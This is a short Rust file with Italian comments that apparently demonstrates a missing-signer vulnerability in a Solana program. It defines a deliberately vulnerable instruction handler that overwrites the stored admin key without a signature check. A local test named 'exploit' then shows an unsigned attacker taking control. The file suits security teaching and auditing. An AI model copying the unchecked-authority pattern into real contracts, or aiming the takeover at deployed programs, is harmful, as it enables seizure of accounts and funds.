// Prova DINAMICA a livello di RUNTIME SVM (solana-program-test): takeover senza
// controllo di firma. Eseguito con istruzioni e account reali del runtime Solana,
// non solo logica. Verificato: `cargo test --release` -> 1 passed.
//
// Dipendenze: solana-program; dev: solana-program-test, solana-sdk, tokio.
use solana_program::{
    account_info::{next_account_info, AccountInfo},
    entrypoint::ProgramResult,
    program_error::ProgramError,
    pubkey::Pubkey,
};

/// VULNERABILE: imposta l'admin (32 byte nei dati dell'account) SENZA verificare
/// che l'autorità abbia firmato -> chiunque ruba il controllo.
pub fn process_instruction(_pid: &Pubkey, accounts: &[AccountInfo], data: &[u8]) -> ProgramResult {
    let it = &mut accounts.iter();
    let state = next_account_info(it)?;
    let _authority = next_account_info(it)?; // ← mai controllato (.is_signer / == admin)
    if data.len() != 32 {
        return Err(ProgramError::InvalidInstructionData);
    }
    let mut d = state.try_borrow_mut_data()?;
    d[..32].copy_from_slice(&data[..32]);
    Ok(())
}

#[cfg(test)]
mod exploit {
    use super::*;
    use solana_program_test::{processor, ProgramTest};
    use solana_sdk::{
        account::Account,
        instruction::{AccountMeta, Instruction},
        pubkey::Pubkey as Pk,
        signature::Signer,
        transaction::Transaction,
    };

    #[tokio::test]
    async fn missing_signer_takeover() {
        let program_id = Pk::new_unique();
        let mut pt = ProgramTest::new("svmprobe", program_id, processor!(process_instruction));

        let state = Pk::new_unique();
        let alice = Pk::new_unique();
        let mut init = vec![0u8; 32];
        init.copy_from_slice(alice.as_ref());
        pt.add_account(state, Account {
            lamports: 1_000_000, data: init, owner: program_id,
            executable: false, rent_epoch: 0,
        });

        let (banks, payer, recent) = pt.start().await;

        // Attaccante NON firmatario sovrascrive l'admin con se stesso
        let attacker = Pk::new_unique();
        let ix = Instruction::new_with_bytes(
            program_id,
            attacker.as_ref(),
            vec![
                AccountMeta::new(state, false),
                AccountMeta::new_readonly(attacker, false), // ← NON signer
            ],
        );
        let mut tx = Transaction::new_with_payer(&[ix], Some(&payer.pubkey()));
        tx.sign(&[&payer], recent);
        banks.process_transaction(tx).await.unwrap();

        let acc = banks.get_account(state).await.unwrap().unwrap();
        assert_eq!(&acc.data[..32], attacker.as_ref(),
                   "takeover: admin sovrascritto senza autorizzazione");
    }
}
